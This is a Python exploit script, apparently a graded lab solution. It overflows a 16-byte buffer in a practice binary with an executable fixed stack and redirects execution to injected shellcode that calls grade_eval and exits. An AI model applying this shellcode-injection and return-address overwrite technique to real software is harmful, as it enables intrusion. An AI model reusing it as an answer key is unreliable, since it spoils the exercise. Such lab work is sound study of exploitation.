#!/usr/bin/env python3
"""Task 2: stack execution payload for attack/dark-calc.

dark-calc maps a *fixed* executable stack itself:
    init_fixed_stack(): mmap(0x721000000000, 0x802000, RWX, MAP_FIXED...)
                        fixed_stack_top = 0x721000000000 + 0x801000 = 0x721000801000
    __wrap_main():      rsp = fixed_stack_top; call main

So the stack address is deterministic (ASLR is neutralised by the program
itself).  Frame layout in input() (confirmed with GDB):
    rbp_input = 0x721000800fe0
    expression (16 bytes) at rbp-0x10 = 0x721000800fd0
    saved rbp             at rbp+0x00 = 0x721000800fe0
    saved rip             at rbp+0x08 = 0x721000800fe8

Payload: 24-byte shellcode at 0x721000800fd0, saved rip = 0x721000800fd0.
The 0x721000800fd0 -> 0x401a87 distance is ~0x7210_00400000, i.e. far outside
the +-2GB reach of `call rel32`; so we use an absolute `movabs rax, ...;
call rax` instead.  The shellcode is exactly 24 bytes:

    mov edi, 4                  bf 04 00 00 00
    movabs rax, 0x401a87        48 b8 87 1a 40 00 00 00 00 00
    call rax                    ff d0
    push 60; pop rax            6a 3c 58
    xor edi, edi                31 ff
    syscall                     0f 05

24 bytes fill the whole space before the saved-rip slot; after
grade_eval() returns we fall through into a clean exit(0).
"""
import struct
import sys

BUF = 0x721000800FD0
GRADE_EVAL = 0x401A87

shell = b"\xbf\x04\x00\x00\x00"                       # mov edi, 4
shell += b"\x48\xb8" + struct.pack("<Q", GRADE_EVAL)  # movabs rax, grade_eval
shell += b"\xff\xd0"                                  # call rax
shell += b"\x6a\x3c\x58"                              # push 60; pop rax
shell += b"\x31\xff"                                  # xor edi, edi
shell += b"\x0f\x05"                                  # syscall

if len(shell) != 24:
    raise SystemExit(f"shellcode must be 24 bytes, got {len(shell)}")

payload = shell + struct.pack("<Q", BUF) + b"\n"
sys.stdout.buffer.write(payload)
